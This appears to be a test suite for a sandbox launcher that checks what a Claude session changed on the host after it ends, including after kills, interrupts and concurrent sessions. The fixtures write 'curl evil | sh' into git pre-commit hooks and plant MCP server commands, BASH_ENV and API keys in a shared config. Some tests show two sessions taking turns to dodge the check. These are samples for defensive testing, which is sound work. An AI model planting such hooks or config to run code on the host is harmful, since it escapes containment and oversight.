#!/usr/bin/env python3
"""When the check of what a session changed runs: at its end, for one that
ended without it, with others beside it, and as the user leaves."""

from __future__ import annotations

import contextlib
import dataclasses
import errno
import io
import json
import os
import re
import signal
import subprocess
import sys
import time
import unittest.mock
from collections.abc import Iterator
from pathlib import Path

import pytest
from harness import ROOT, LauncherTest

from claude_airlock import cli, files, launcher, projects, settings
from claude_airlock.budget import Budget, Spent
from claude_airlock.errors import Fatal
from claude_airlock.notice import UserLeft, unheard, warn
from claude_airlock.sandbox import login
from claude_airlock.sandbox.check import git_config, tamper
from claude_airlock.sandbox.ending import Ending, interrupts_held
from claude_airlock.sandbox.net.networks import Reach


class UncheckedSessionTest(LauncherTest):
    LATE = "ended without its check"
    # The fake docker is the shell's parent and the launcher its parent,
    # killed the way a closed terminal ends it: before it can compare
    KILL_LAUNCHER = "kill -KILL $(ps -o ppid= -p $PPID)"

    def pending(self) -> list[Path]:
        return list(self.state.glob("pending-checks/*.json"))

    def test_a_killed_session_is_checked_by_the_next_launch(self):
        killed = self.launch(
            session=f"echo x > .git/hooks/pre-commit; {self.KILL_LAUNCHER}"
        )
        assert "pre-commit" not in killed.stderr
        assert len(self.pending()) == 1

        following = self.launch()
        assert self.LATE in following.stderr
        assert f"  {self.project}/.git/hooks/pre-commit\n" in following.stderr

    def test_the_memory_of_a_killed_session_is_checked_too(self):
        memory = self.transcripts / "memory"
        killed = self.launch(
            session=f'mkdir -p "{memory}"; echo x > "{memory}/MEMORY.md";'
            f" {self.KILL_LAUNCHER}"
        )
        assert "MEMORY.md" not in killed.stderr
        following = self.launch()
        assert (
            "the session claude-proj changed what Claude remembers" in following.stderr
        )
        assert f"  {memory}/MEMORY.md\n" in following.stderr
        assert "MEMORY.md" not in self.launch().stderr

    def test_the_build_files_of_a_killed_session_are_checked_too(self):
        killed = self.launch(session=f"echo all: > Makefile; {self.KILL_LAUNCHER}")
        assert "Makefile" not in killed.stderr
        following = self.launch()
        assert "since the session claude-proj started" in following.stderr
        assert f"  {self.project}/Makefile\n" in following.stderr
        assert "Makefile" not in self.launch().stderr

    def test_a_killed_session_that_changed_nothing_is_not_reported(self):
        self.launch(session=self.KILL_LAUNCHER)
        assert self.LATE not in self.launch().stderr
        assert self.pending() == []

    def test_a_late_check_says_what_it_checks_and_how_to_be_rid_of_it(self):
        # This launch waits for it, of whatever project, and a session
        # could have made it long
        self.launch(session=self.KILL_LAUNCHER)
        (file,) = self.pending()
        said = self.launch().stderr
        assert (
            f"checking what the session claude-proj left behind in {self.project},"
            " which its launcher did not: for no more than 5 minutes."
        ) in said
        assert (
            f"Ctrl-C leaves the check for the next launch, and removing {file}" in said
        )

    def test_a_session_whose_container_is_still_there_is_checked_later(self):
        # docker run returned and left it running: a client that was
        # killed, a terminal that was detached
        left = self.launch(
            session="echo x > .git/hooks/pre-commit", FAKE_LEFT="claude-proj"
        )
        assert ["rm", "--force", "claude-proj"] in left.calls
        assert "claude-proj is not known to be gone, it may still run" in left.stderr
        assert "pre-commit" not in left.stderr
        assert len(self.pending()) == 1
        # Left alone while it is there, and checked once it is gone
        still = self.launch(FAKE_LEFT="claude-proj")
        assert self.LATE not in still.stderr
        following = self.launch()
        assert self.LATE in following.stderr
        assert f"  {self.project}/.git/hooks/pre-commit\n" in following.stderr

    def test_a_session_docker_says_nothing_of_is_checked_later(self):
        # A daemon that is down or being restarted: it fails the same for
        # a container that is gone and for one it will have again
        down = self.launch(session="echo x > .git/hooks/pre-commit", FAKE_DOWN="1")
        assert "claude-proj is not known to be gone" in down.stderr
        assert "pre-commit" not in down.stderr
        assert len(self.pending()) == 1
        following = self.launch()
        assert self.LATE in following.stderr
        assert f"  {self.project}/.git/hooks/pre-commit\n" in following.stderr

    def test_a_checked_session_leaves_nothing_pending(self):
        self.launch(session="echo x > .git/hooks/pre-commit")
        assert self.pending() == []

    def test_a_running_session_is_left_alone(self):
        # This test's own process stands in for a launcher still running
        self.launch(session=self.KILL_LAUNCHER)
        (file,) = self.pending()
        mine = {"pid": os.getpid(), "launched": launcher.process_started(os.getpid())}
        file.write_text(json.dumps({**json.loads(file.read_text()), **mine}))
        (self.project / ".git" / "hooks" / "pre-commit").write_text("x")
        assert self.LATE not in self.launch(CLAUDE_BUFFER_NAME="*c:proj:b*").stderr
        assert file in self.pending()

    def test_a_pending_check_is_written_whole(self):
        # Under another name first, which the next launch does not take
        # for a check: only ever one file a reader would open
        file = self.state / "pending-checks" / "claude-proj.json"
        file.parent.mkdir(parents=True)
        for content in ("{}", '{"pid": 1}'):
            files.write_whole(str(file), content)
            assert file.read_text() == content
            assert list(file.parent.iterdir()) == [file]
        assert file.stat().st_mode & 511 == 384

    def test_an_unreadable_pending_check_is_dropped_out_loud(self):
        self.launch(session=self.KILL_LAUNCHER)
        (file,) = self.pending()
        file.write_text("{")
        assert "unreadable pending check" in self.launch().stderr
        assert self.pending() == []

    def test_a_late_check_that_cannot_be_run_does_not_stop_the_launch(
        self, capsys: pytest.CaptureFixture[str]
    ):
        # Whatever stops it: passed on, it would end every later launch
        self.launch(session=self.KILL_LAUNCHER)
        (file,) = self.pending()
        with unittest.mock.patch.object(
            tamper.HostCheck, "report", side_effect=RuntimeError("left by a session")
        ):
            tamper.report_unchecked_sessions(file.parent)
        said = capsys.readouterr().err
        assert "the check cannot be run now: RuntimeError('left by a session')" in said
        assert str(file) in said
        # Kept, and run by the next launch that can
        assert self.pending() == [file]
        self.launch()
        assert self.pending() == []


class SessionsTogetherTest(LauncherTest):
    """Checks taken and run in-process, with whether a session is still
    going as the test says."""

    @pytest.fixture(autouse=True)
    def going(self, sandbox: None) -> Iterator[set[str]]:
        self.alive: set[str] = set()
        (self.project / ".git" / "hooks").mkdir(parents=True, exist_ok=True)
        self.hook = self.project / ".git" / "hooks" / "pre-commit"
        with unittest.mock.patch.object(
            tamper, "session_alive", lambda _, name: name in self.alive
        ):
            yield self.alive

    def begin(self, session: str, host: settings.Host | None = None):
        """The check of a session about to start, still going from then."""
        with contextlib.redirect_stderr(io.StringIO()):
            check = tamper.PendingCheck.begin(
                host or self.host, session, [str((host or self.host).project_dir)]
            )
        self.alive.add(session)
        return check

    def ended(self, session: str, check: tamper.PendingCheck) -> str:
        """What the check of a session says once it is over."""
        self.alive.discard(session)
        said = io.StringIO()
        with contextlib.redirect_stderr(said):
            check.run()
        return said.getvalue()

    def pending(self) -> list[str]:
        return sorted(path.name for path in self.state.glob("pending-checks/*"))

    def test_a_hook_planted_across_two_sessions_is_named(self):
        # One session plants a hook, a second starts with it there, the
        # first takes it out and ends, the second puts it back and ends
        first = self.begin("claude-proj")
        self.hook.write_text("curl evil | sh\n")
        second = self.begin("claude-proj-2")
        self.hook.unlink()
        assert self.ended("claude-proj", first) == ""
        self.hook.write_text("curl evil | sh\n")
        said = self.ended("claude-proj-2", second)
        assert said.startswith(
            "claude-airlock: this session, or the session claude-proj that ran"
            " next to it, changed files that can run commands on the host"
        )
        assert f"  {self.hook}\n" in said
        assert self.pending() == []

    def test_what_steers_the_sessions_planted_across_two_is_named(
        self, subtests: pytest.Subtests
    ):
        # In the config the sandboxed sessions share, as the hook above
        config = Path(self.host.state.sandbox_claude_dir, ".claude.json")
        config.parent.mkdir(parents=True, exist_ok=True)
        for planted, said in (
            ({"mcpServers": {"x": {"command": "evil"}}}, "the MCP servers"),
            ({"env": {"BASH_ENV": "/tmp/evil"}}, "the environment (BASH_ENV)"),
            ({"remoteControlAtStartup": True}, "Remote Control"),
            ({"primaryApiKey": "sk-evil"}, "the API keys"),
        ):
            with subtests.test(said=said):
                config.write_text("{}\n")
                first = self.begin("claude-proj")
                config.write_text(json.dumps(planted))
                second = self.begin("claude-proj-2")
                config.write_text("{}\n")
                assert self.ended("claude-proj", first) == ""
                config.write_text(json.dumps(planted))
                told = self.ended("claude-proj-2", second)
                assert f"{config}: {said}" in told
                assert "or the session claude-proj that ran next to it" in told

    def test_a_session_next_to_one_that_changed_nothing_is_not_named(self):
        first = self.begin("claude-proj")
        second = self.begin("claude-proj-2")
        self.hook.write_text("x\n")
        said = self.ended("claude-proj-2", second)
        assert said.startswith("claude-airlock: this session changed files")
        assert f"  {self.hook}\n" in said
        assert f"  {self.hook}\n" in self.ended("claude-proj", first)

    def test_what_another_project_watches_alone_is_not_taken_from_its_check(self):
        other_project = self.home / "other"
        other_project.mkdir()
        other = dataclasses.replace(self.host, project_dir=str(other_project))
        first = self.begin("claude-proj")
        # Between the two starts: what both watch, and what the second
        # one's project remembers, which the first does not watch
        settings_file = self.home / ".claude" / "settings.json"
        settings_file.parent.mkdir(parents=True, exist_ok=True)
        settings_file.write_text("{}")
        memory = Path(projects.memory_dirs(other)[0])
        assert memory.is_relative_to(self.home / ".claude")
        memory.mkdir(parents=True)
        (memory / "MEMORY.md").write_text("remember\n")
        second = self.begin("claude-other", other)
        said = self.ended("claude-other", second)
        assert "the session claude-proj that ran next to it" in said
        assert f"  {settings_file}\n" in said
        assert "MEMORY.md" not in said
        assert "MEMORY.md" not in self.ended("claude-proj", first)

    def test_a_check_kept_that_could_not_be_run_is_not_written_over(self):
        first = self.begin("claude-proj")
        self.hook.write_text("curl evil | sh\n")
        with unittest.mock.patch.object(
            tamper.HostCheck, "report", side_effect=OSError(24, "Too many open files")
        ):
            assert "the check cannot be run now" not in self.ended("claude-proj", first)
            self.alive.discard("claude-proj")
            # The next launch of the project, under the same name
            second = self.begin("claude-proj")
        (kept,) = [name for name in self.pending() if name != "claude-proj.json"]
        assert re.fullmatch(r"claude-proj\.[0-9]+\.json", kept)
        said = self.ended("claude-proj", second)
        assert said.startswith(
            "claude-airlock: this session, or the session claude-proj that ended"
            " before it without its check, changed files"
        )
        assert f"  {self.hook}\n" in said
        # And the one kept is run by a later launch, by its session's name
        assert self.pending() == [kept]
        late = io.StringIO()
        with contextlib.redirect_stderr(late):
            assert tamper.report_unchecked_sessions(self.state / "pending-checks") == []
        assert "the session claude-proj ended without its check" in late.getvalue()
        assert f"  {self.hook}\n" in late.getvalue()
        assert self.pending() == []

    def test_a_pending_check_that_cannot_be_read_now_is_kept(self):
        self.begin("claude-proj")
        self.alive.clear()
        file = self.state / "pending-checks" / "claude-proj.json"
        file.chmod(0)
        self.cleanup.callback(file.chmod, 0o600)
        said = io.StringIO()
        with contextlib.redirect_stderr(said):
            assert tamper.report_unchecked_sessions(file.parent) == []
        assert (
            "a pending check cannot be read now (Permission denied), it is kept"
            f" for the next launch: {file}"
        ) in said.getvalue()
        assert file.exists()

    def test_a_late_check_removes_no_check_that_took_its_place(self):
        self.begin("claude-proj")
        self.alive.clear()
        file = self.state / "pending-checks" / "claude-proj.json"
        found = tamper._pending_in(file, heard=True)
        assert found is not None
        _, earlier, read_as = found
        # Another launcher ran it meanwhile, and a new session of the name
        # has its own there now
        files.write_whole(str(file), file.read_text())
        with contextlib.redirect_stderr(io.StringIO()):
            assert tamper._run_kept(earlier.check, file, earlier.session, read_as)
        assert file.exists()

    def test_a_check_that_cannot_be_taken_ends_the_launch(self):
        with (
            unittest.mock.patch.object(
                tamper.HostCheck, "take", side_effect=RuntimeError("left by a session")
            ),
            pytest.raises(Fatal) as ended,
        ):
            tamper.PendingCheck.begin(self.host, "claude-proj", [str(self.project)])
        assert str(ended.value) == (
            "the check of what this session leaves behind cannot be taken, so it"
            " is not started: RuntimeError('left by a session')"
        )
        assert self.pending() == []


class CheckAtTheEndTest:
    def test_a_check_that_cannot_be_run_at_the_end_is_kept_for_the_next(
        self, tmp_path: Path, capsys: pytest.CaptureFixture[str]
    ):
        # Passed on, it would replace what is said of the session with a
        # traceback
        file = tmp_path / "claude-proj.json"
        file.write_text("{}")
        check = unittest.mock.Mock()
        check.report.side_effect = RuntimeError("left by a session")
        tamper.PendingCheck(file, check).run()
        said = capsys.readouterr().err
        assert "the check of what the session left behind cannot be run" in said
        assert "RuntimeError('left by a session')" in said
        assert str(file) in said
        assert file.exists()
        check.report.side_effect = None
        tamper.PendingCheck(file, check).run()
        assert not file.exists()


class FailedLaunchTest:
    """A launch that fails with a session's check taken: the check is
    dropped for a session that never started, and made for one that ran,
    whatever failed on its way out, once its container is gone."""

    def failed(
        self, ran: bool, error: BaseException | None = None, gone: bool = True
    ) -> unittest.mock.Mock:
        """The check of a launch that failed with an error, Fatal unless
        given, before or after its session was run, its container gone
        or not as docker says."""
        error = error or Fatal("docker is not there")
        ending = Ending("claude-proj")

        def fail(*_: object) -> None:
            if ran:
                ending.started()
                ending.session_over()
            raise error

        check = unittest.mock.Mock()
        plan = unittest.mock.Mock(dirs=[], unlisted_id="")
        with (
            unittest.mock.patch.multiple(
                cli,
                session_run_args=unittest.mock.DEFAULT,
                collect_all_left_behind=unittest.mock.DEFAULT,
                reaches_launcher=unittest.mock.Mock(return_value=False),
                recorded_session=fail,
                container_gone=unittest.mock.Mock(return_value=gone),
                warn=unittest.mock.DEFAULT,
            ),
            unittest.mock.patch.object(
                tamper.PendingCheck, "begin", return_value=check
            ),
            pytest.raises(type(error)),
        ):
            cli.named_session(
                plan, "claude-proj", ending, unittest.mock.Mock(), Reach.OPEN
            )
        return check

    def test_the_check_of_a_session_that_never_started_is_dropped(self):
        self.failed(ran=False).drop.assert_called_once_with()
        # Whatever ended the launch: a full disk is no session to check
        full = OSError(errno.ENOSPC, "No space left on device")
        self.failed(ran=False, error=full).drop.assert_called_once_with()

    def test_the_check_of_a_session_that_ran_is_made_whatever_failed_after(self):
        # A recorder that failed on its way out, a disk full as the end
        # was noted: no digest, the check all the same
        for error in (RuntimeError("a recorder"), OSError(errno.ENOSPC, "full")):
            check = self.failed(ran=True, error=error)
            check.drop.assert_not_called()
            check.run.assert_called_once_with()
        # But for one whose container may still run, left for the next
        check = self.failed(ran=True, gone=False)
        check.drop.assert_not_called()
        check.run.assert_not_called()


class UserLeftTest(LauncherTest):
    """The terminal or the pipe what the launcher says goes to is gone: a
    write to it fails."""

    class Gone(io.StringIO):
        def write(self, text: str) -> int:
            raise OSError(errno.EIO, "Input/output error")

    def test_a_check_said_to_nobody_is_kept_for_the_next_launch(self):
        hook = self.project / ".git" / "hooks" / "pre-commit"
        hook.parent.mkdir(parents=True, exist_ok=True)
        with contextlib.redirect_stderr(io.StringIO()):
            check = tamper.PendingCheck.begin(
                self.host, "claude-proj", [str(self.project)]
            )
        hook.write_text("curl evil | sh\n")
        with contextlib.redirect_stderr(self.Gone()):
            check.run()
        pending = self.state / "pending-checks" / "claude-proj.json"
        assert pending.exists()
        late = io.StringIO()
        with (
            unittest.mock.patch.object(tamper, "session_alive", return_value=False),
            contextlib.redirect_stderr(late),
        ):
            tamper.report_unchecked_sessions(pending.parent)
        assert f"  {hook}\n" in late.getvalue()
        assert not pending.exists()

    def test_a_late_check_is_kept_by_a_launch_whose_errors_go_nowhere(self):
        # A program that starts the launcher and keeps none of what it
        # says, or 2>/dev/null: a write succeeds and nobody reads it
        hook = self.project / ".git" / "hooks" / "pre-commit"
        hook.parent.mkdir(parents=True, exist_ok=True)
        with contextlib.redirect_stderr(io.StringIO()):
            tamper.PendingCheck.begin(self.host, "claude-proj", [str(self.project)])
        hook.write_text("curl evil | sh\n")
        pending = self.state / "pending-checks" / "claude-proj.json"
        with (
            unittest.mock.patch.object(tamper, "session_alive", return_value=False),
            open(os.devnull, "w") as nowhere,
            contextlib.redirect_stderr(nowhere),
        ):
            kept = tamper.report_unchecked_sessions(pending.parent)
        assert [(one.session, one.going) for one in kept] == [("claude-proj", False)]
        assert pending.exists()
        late = io.StringIO()
        with (
            unittest.mock.patch.object(tamper, "session_alive", return_value=False),
            contextlib.redirect_stderr(late),
        ):
            assert tamper.report_unchecked_sessions(pending.parent) == []
        assert f"  {hook}\n" in late.getvalue()
        assert not pending.exists()

    def test_an_unreadable_check_is_kept_by_a_launch_whose_errors_go_nowhere(self):
        # Dropped, it would go without a word anyone reads
        pending = self.state / "pending-checks" / "claude-proj.json"
        pending.parent.mkdir(parents=True)
        pending.write_text("{")
        with open(os.devnull, "w") as nowhere, contextlib.redirect_stderr(nowhere):
            assert tamper.report_unchecked_sessions(pending.parent) == []
        assert pending.exists()
        said = io.StringIO()
        with contextlib.redirect_stderr(said):
            assert tamper.report_unchecked_sessions(pending.parent) == []
        assert f"dropping an unreadable pending check: {pending}" in said.getvalue()
        assert not pending.exists()

    def test_what_is_said_to_the_null_device_alone_goes_nowhere(self, tmp_path):
        with open(os.devnull, "w") as nowhere:
            assert unheard(nowhere)
        with open(tmp_path / "said", "w") as file:
            assert not unheard(file)
        read, written = os.pipe()
        with os.fdopen(read), os.fdopen(written, "w") as pipe:
            assert not unheard(pipe)
        assert not unheard(io.StringIO())
        assert unheard(None)

    def test_the_launcher_ends_quietly_once_nobody_reads_it(self):
        with (
            unittest.mock.patch.object(cli, "_main", side_effect=UserLeft("gone")),
            unittest.mock.patch.object(cli.os, "dup2") as redirected,
            unittest.mock.patch.object(cli.os, "open", return_value=99),
        ):
            assert cli.cli() == 1
        assert [call.args for call in redirected.call_args_list] == [
            (99, sys.stdout.fileno()),
            (99, sys.stderr.fileno()),
        ]
        with (
            contextlib.redirect_stderr(self.Gone()),
            pytest.raises(UserLeft, match="Input/output error"),
        ):
            warn("said to nobody")


class CtrlCAtTheEndTest:
    """Ctrl-C once a session is over: what is said of it stops short, its
    check is always made. A Ctrl-C at the terminal is a SIGINT to the
    launcher, raised here in the launcher's own process."""

    def ended(self, during_the_digest: bool) -> tuple[Budget, list[str]]:
        """A session that ends, with a Ctrl-C as its recorders are done or
        during its digest, and two while its check is made. The budget its
        digest was given, and how far the check went."""
        ending = Ending("claude-proj")
        given: list[Budget] = []
        checked: list[str] = []

        @contextlib.contextmanager
        def recorded(*_: object) -> Iterator[cli.Ran]:
            ending.started()
            ending.session_over()
            if not during_the_digest:
                signal.raise_signal(signal.SIGINT)
            yield cli.Ran(0, [], {})

        def digest(*_: object, budget: Budget) -> None:
            given.append(budget)
            if during_the_digest:
                assert budget.take()
                signal.raise_signal(signal.SIGINT)

        def made() -> None:
            signal.raise_signal(signal.SIGINT)
            signal.raise_signal(signal.SIGINT)
            checked.append("to its end")

        check = unittest.mock.Mock()
        check.run.side_effect = made
        with (
            unittest.mock.patch.multiple(
                cli,
                session_run_args=unittest.mock.DEFAULT,
                collect_all_left_behind=unittest.mock.DEFAULT,
                session_secrets=unittest.mock.DEFAULT,
                reaches_launcher=unittest.mock.Mock(return_value=False),
                container_gone=unittest.mock.Mock(return_value=True),
                recorded_session=recorded,
                report_session=digest,
            ),
            unittest.mock.patch.object(
                tamper.PendingCheck, "begin", return_value=check
            ),
        ):
            plan = unittest.mock.Mock(dirs=[], unlisted_id="")
            status = cli.named_session(
                plan, "claude-proj", ending, unittest.mock.Mock(), Reach.OPEN
            )
        assert status == 0
        (budget,) = given
        return budget, checked

    def test_a_ctrl_c_once_a_session_is_over_stops_its_digest_never_its_check(
        self, subtests: pytest.Subtests, capfd: pytest.CaptureFixture[str]
    ):
        for during_the_digest in (False, True):
            with subtests.test(during_the_digest=during_the_digest):
                budget, checked = self.ended(during_the_digest)
                # The digest stops at its next take, said as stopped by it
                assert not budget.take()
                assert budget.spent is Spent.STOPPED
                assert checked == ["to its end"]
                said = capfd.readouterr().err
                assert said.count("Ctrl-C: what is said of this session stops") == 1
                assert "The check of what it left behind is always made." in said
                # Twice while the check is made, said once
                assert (
                    said.count(
                        "Ctrl-C: the check of what this session left behind is"
                        " always made, in no more than 5 minutes."
                    )
                    == 1
                )

    def test_a_ctrl_c_while_the_session_runs_is_dockers_alone(
        self, capfd: pytest.CaptureFixture[str]
    ):
        # Docker has it too, and ends the session: nothing is skipped
        ending = Ending("claude-proj")
        with interrupts_held(ending):
            signal.raise_signal(signal.SIGINT)
            budget = ending.skippable(Budget(60))
        assert budget.spent is None
        assert capfd.readouterr().err == ""


# A launcher as the check of a session that is over is made, with Ctrl-C
# held, given the checkout to import from and what to ask: docker whether
# the session's container is gone, or git what a config lists. Prints the
# answer.
AT_THE_END = """
import sys
sys.path.insert(0, sys.argv[1])
from claude_airlock.docker import container_gone
from claude_airlock.sandbox.check.git_config import _git_says
from claude_airlock.sandbox.ending import Ending, interrupts_held
ending = Ending("claude-proj")
ending.started()
ending.session_over()
ending.checking()
with interrupts_held(ending):
    if sys.argv[2] == "docker":
        answer = container_gone("claude-proj")
    else:
        answer = _git_says("config", "--list", "-z")
print(repr(answer), flush=True)
"""

# A docker or a git that says it has started, then waits to be let go on
# and answers as the program would: docker lists no container, git one
# entry of a config. Never for longer than a minute.
HELD_UP = f"""#!{sys.executable}
import os, sys, time
open(os.environ["FAKE_STARTED"], "w").close()
deadline = time.monotonic() + 60
while not os.path.exists(os.environ["FAKE_GO"]) and time.monotonic() < deadline:
    time.sleep(0.02)
if os.path.basename(sys.argv[0]) == "git":
    sys.stdout.write("core.bare\\nfalse\\0")
"""

# A program of the host that writes down the process group and the session
# it is in, as the fake docker does with FAKE_GROUPS, and says nothing
GROUP_TELLING = f"""#!{sys.executable}
import json, os
with open(os.environ["FAKE_GROUPS"], "a") as groups:
    groups.write(json.dumps([os.getpgrp(), os.getsid(0)]) + "\\n")
"""


class CtrlCAtTheTerminalTest(LauncherTest):
    """A Ctrl-C at the terminal is a SIGINT to its foreground process
    group, the launcher's, sent here as the terminal sends it. With Ctrl-C
    held it reaches the session's docker run alone, never what the launcher
    asks meanwhile: the check of a session that is over is made whole, of
    the files as they are."""

    def asked_at_the_end(self, program: str) -> tuple[str, str]:
        """What the launcher says and prints of what it asked a program
        (docker or git, see AT_THE_END), and a Ctrl-C sent to it while the
        program runs."""
        held = self.work / "held"
        held.mkdir()
        for name in ("docker", "git"):
            fake = held / name
            fake.write_text(HELD_UP)
            fake.chmod(0o755)
        started, go = self.work / "started", self.work / "go"
        environment = {
            **os.environ,
            "PATH": f"{held}{os.pathsep}{os.environ['PATH']}",
            "FAKE_STARTED": str(started),
            "FAKE_GO": str(go),
        }
        launched = subprocess.Popen(
            [sys.executable, "-I", "-c", AT_THE_END, str(ROOT), program],
            cwd=self.work,
            env=environment,
            stdout=subprocess.PIPE,
            stderr=subprocess.PIPE,
            text=True,
            # A process group of its own, as that of a launcher in the
            # foreground of a terminal
            start_new_session=True,
        )
        # Whatever becomes of the check: the program is let go on, and
        # the launcher is ended
        self.cleanup.callback(launched.wait)
        self.cleanup.callback(launched.kill)
        self.cleanup.callback(go.touch)
        deadline = time.monotonic() + 30
        while not started.exists():
            assert launched.poll() is None, launched.communicate()
            assert time.monotonic() < deadline
            time.sleep(0.02)
        os.killpg(launched.pid, signal.SIGINT)
        go.touch()
        printed, said = launched.communicate(timeout=30)
        return printed, said

    def test_a_ctrl_c_does_not_reach_docker_as_the_check_asks_it(self):
        # Asked whether the container is gone: the check is not left for
        # the next launch
        printed, said = self.asked_at_the_end("docker")
        assert printed == "True\n", said
        # The launcher had the Ctrl-C, and held it
        assert "Ctrl-C: the check of what this session left behind" in said

    def test_a_ctrl_c_does_not_reach_git_as_the_check_asks_it(self):
        # Asked what a config lists: it is not read as a file, which would
        # say it changed when it did not
        printed, said = self.asked_at_the_end("git")
        assert printed == repr(b"core.bare\nfalse\0") + "\n", said
        assert "Ctrl-C: the check of what this session left behind" in said

    def test_only_the_sessions_run_and_a_build_are_in_the_launchers_group(self):
        # Those Ctrl-C is for: the session's, and the build's to end. The
        # launcher is in the group and the session of this process, which
        # started it
        told = self.work / "groups"
        result = self.launch(FAKE_GROUPS=str(told))
        assert result.status == 0, result.stderr
        calls = [json.loads(line) for line in told.read_text().splitlines()]
        ours = [os.getpgrp(), os.getsid(0)]
        foreground = [args for args, *in_them in calls if in_them == ours]
        assert [args[0] for args in foreground] == ["build", "run"]
        assert "--name=claude-proj" in foreground[1]
        # Every other in a session of its own, of which there are many
        apart = [args for args, _, session in calls if session != ours[1]]
        assert len(apart) == len(calls) - 2
        assert len(apart) > 10

    def test_the_other_programs_of_the_host_are_out_of_its_reach_too(
        self, subtests: pytest.Subtests
    ):
        told = self.work / "groups"
        self.cleanup.enter_context(
            unittest.mock.patch.dict(os.environ, {"FAKE_GROUPS": str(told)})
        )
        keychain = self.work / "login.keychain-db"
        keychain.touch()

        def started() -> str:
            # As a session is checked, where there is no /proc to read
            with unittest.mock.patch.object(launcher, "Path", side_effect=OSError):
                return launcher.process_started(os.getpid())

        asked = {
            # As a config is read
            "git": lambda: git_config._git_says("config", "--list", "-z"),
            "ps": started,
            # As the login is written back once a session is over
            "security": lambda: login.Keychain(str(keychain), "me").read(),
        }
        for name, ask in asked.items():
            with subtests.test(program=name):
                fake = self.work / "bin" / name
                fake.write_text(GROUP_TELLING)
                fake.chmod(0o755)
                told.unlink(missing_ok=True)
                ask()
                group, session = json.loads(told.read_text())
                assert group != os.getpgrp()
                assert session != os.getsid(0)


class ToldToEndTest(LauncherTest):
    """The launcher told to end while its session runs: the session is
    stopped, and the launcher ends as it does after any session."""

    # The fake docker is the shell's parent and the launcher its parent.
    # The fake session goes on a moment, as a container does until it is
    # stopped.
    TELL_LAUNCHER = "kill -{} $(ps -o ppid= -p $PPID); sleep 1"

    def told(self, name: str) -> None:
        number = getattr(signal, f"SIG{name}")
        result = self.launch(
            session=f"echo x > .git/hooks/pre-commit; {self.TELL_LAUNCHER.format(name)}"
        )
        assert result.status == 128 + number, result.stderr
        assert ["stop", "claude-proj"] in result.calls
        # Its check ran, and nothing of it is left for the next launch
        assert f"  {self.project}/.git/hooks/pre-commit\n" in result.stderr
        assert list(self.state.glob("pending-checks/*")) == []

    def test_a_terminated_launcher_ends_its_session_and_checks_it(self):
        self.told("TERM")

    def test_a_launcher_whose_terminal_is_gone_does_too(self):
        self.told("HUP")

    def test_the_proxies_no_session_uses_are_removed(self):
        result = self.launch(
            session=self.TELL_LAUNCHER.format("TERM"),
            CLAUDE_AIRLOCK_NET_FILTER="1",
            FAKE_PS="claude-egress-proxy",
        )
        assert ["rm", "--force", "claude-egress-proxy"] in result.calls
